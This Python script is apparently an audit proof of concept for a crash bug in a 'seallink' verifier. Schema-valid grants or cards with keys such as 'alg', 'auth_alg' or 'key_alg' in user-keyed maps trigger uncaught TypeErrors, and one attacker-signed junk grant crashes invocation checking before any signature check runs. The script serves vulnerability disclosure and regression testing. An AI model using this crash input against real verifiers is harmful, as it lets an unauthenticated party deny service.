#!/usr/bin/env python3
"""
F-01 (HIGH) — Uncaught TypeError in the mandatory wire pipeline (SPEC-01 §7 Step 9a / Step 9b.3)
on schema-valid Core objects whose *user-keyed* map carries a key named like a crypto member.

Root cause
----------
`_uses_webauthn_fido2` (tools/seallink_verifier.py:348-365) and `_collect_curve_key_errors`
(tools/seallink_verifier.py:384-484) are *name-driven* recursive scanners. They descend into the
user-keyed maps `Capability.where` (schemas/common.schema.json `$defs/Capability/properties/where`,
no `propertyNames` restriction) and `card.avatars`, because `_is_opaque_user_map`
(tools/seallink_verifier.py:333-345) does not list them. There a key such as `alg` holds an
*object* (a ConstraintPredicate / AvatarRef), and

    obj.get("alg") in sl.FIDO2_ALGS                 # verifier.py:354  -> hash(dict) -> TypeError
    _CURVE_VALIDATORS.get(obj["auth_alg"])          # verifier.py:457  -> hash(dict) -> TypeError
    _CURVE_VALIDATORS.get(obj["key_alg"])           # verifier.py:461  -> hash(dict) -> TypeError

raise instead of returning a refusal code.

Impact
------
* Step 9a variant: every verifier running the DEFAULT module set (`enabled_modules = {"core"}`,
  CONFORMANCE.md §1.1) crashes on a perfectly valid Core grant that merely constrains an action
  argument called `alg` (e.g. a signing API `{"where": {"alg": {"eq": "ES256"}}}`).
* Step 9b.3 variant: crashes regardless of the enabled modules.
* The crash fires BEFORE any signature / chain / policy-binding check, so the attacker needs no
  key material that the victim trusts: appending one junk grant to an invocation bundle is enough
  to make `Tier1Verifier.verify_invocation` raise (PoC part C).

Exit code 0 == vulnerability reproduced.
"""

from __future__ import annotations

import copy

from _common import Report, core_verifier, fido2_verifier, load_vector, rm, run_case, sl, wire

R = Report("F-01  Step 9a / 9b.3 name-driven scanners crash on user-keyed maps (uncaught TypeError)")

t1 = load_vector("trace-01-mail-offline-revoke.json")
base_grant_payload = t1["grant"]["object"]["payload"]
attacker_sk = sl.deterministic_privkey("audit-spec1-crypto:attacker")  # NOT a key the victim trusts
core = core_verifier()
f2 = fido2_verifier()


def grant_with_where(where: dict) -> dict:
    p = copy.deepcopy(base_grant_payload)
    p["capabilities"] = [{"action": "com.example/sign", "target": p["capabilities"][0]["target"], "where": where}]
    return sl.sign_envelope(p, [attacker_sk])


R.section("Control: the same grant with a harmless `where` key is wire-valid on both module sets")
ctl = grant_with_where({"folder": {"eq": "x"}})
R.check("where{folder} core-only -> OK", wire(core, ctl) == "OK", wire(core, ctl))
R.check("where{folder} webauthn-fido2 enabled -> OK", wire(f2, ctl) == "OK", wire(f2, ctl))

R.section("A. Step 9a (_uses_webauthn_fido2, verifier.py:354) — default core-only verifier")
for key in ("alg", "auth_alg"):
    g = grant_with_where({key: {"eq": "ES256"}})
    res_core = wire(core, g)
    res_f2 = wire(f2, g)
    R.check(f"where{{{key}}} core-only -> uncaught TypeError", res_core.startswith("EXCEPTION TypeError"), res_core)
    R.check(f"where{{{key}}} with webauthn-fido2 enabled -> OK (object IS valid)", res_f2 == "OK", res_f2)

R.section("B. Step 9b.3 (_collect_curve_key_errors, verifier.py:457/461) — ALL module sets")
for keys in (("auth_alg", "auth_pubkey"), ("key_alg", "key_hex")):
    g = grant_with_where({k: {"eq": "a"} for k in keys})
    for name, v in (("core-only", core), ("webauthn-fido2", f2)):
        res = wire(v, g)
        R.check(f"where{{{','.join(keys)}}} [{name}] -> uncaught TypeError", res.startswith("EXCEPTION TypeError"), res)

R.section("A'. Same defect through seallink-card/1 `avatars` (keys ^[a-z0-9][a-z0-9._-]{0,31}$)")
card = {
    "contact": "alice@example.org", "display": "Alice", "kind": "person", "name": "id/alice", "network": "main",
    "relays": [], "replaces": 0, "role": "owner", "seq": 1, "transports": [], "type": "seallink-card/1",
}
avatar = {"bytes": 1024, "locators": ["https://cdn.example.org/a.png"], "mime": "image/png", "sha256": "11" * 32}
R.check("card with avatars{work} -> OK (control)", wire(core, {**card, "avatars": {"work": avatar}}) == "OK")
res = wire(core, {**card, "avatars": {"alg": avatar}})
R.check("card with avatars{alg} core-only -> uncaught TypeError", res.startswith("EXCEPTION TypeError"), res)
res = wire(f2, {**card, "avatars": {"key_alg": avatar, "key_hex": avatar}})
R.check("card with avatars{key_alg,key_hex} [webauthn-fido2] -> uncaught TypeError", res.startswith("EXCEPTION TypeError"), res)

R.section("C. End-to-end: unauthenticated crash of Tier1Verifier.verify_invocation via one junk bundle grant")
fx = rm._base_invocation_fixture()
case = {"runner": "invocation", "module": "core", "inputs": {k: v for k, v in fx.items() if not k.startswith("_")}}
R.check("baseline invocation fixture -> ADMIT", run_case(copy.deepcopy(case)) == ("ADMIT", None))
hostile = copy.deepcopy(case)
hostile["inputs"]["bundle"]["grants"].append(grant_with_where({"alg": {"eq": "ES256"}}))
try:
    out = run_case(hostile)
    crashed = False
    detail = f"returned {out}"
except TypeError as exc:
    crashed = True
    detail = f"TypeError: {exc}"
R.check("same invocation + 1 attacker-signed junk grant in bundle -> verify_invocation raises", crashed, detail)

R.finish(
    "EXPLOIT CONFIRMED — wire pipeline raises an uncaught TypeError on schema-valid Core input.",
    "NOT REPRODUCED — the scanners returned deterministic refusal codes (already fixed?).",
)
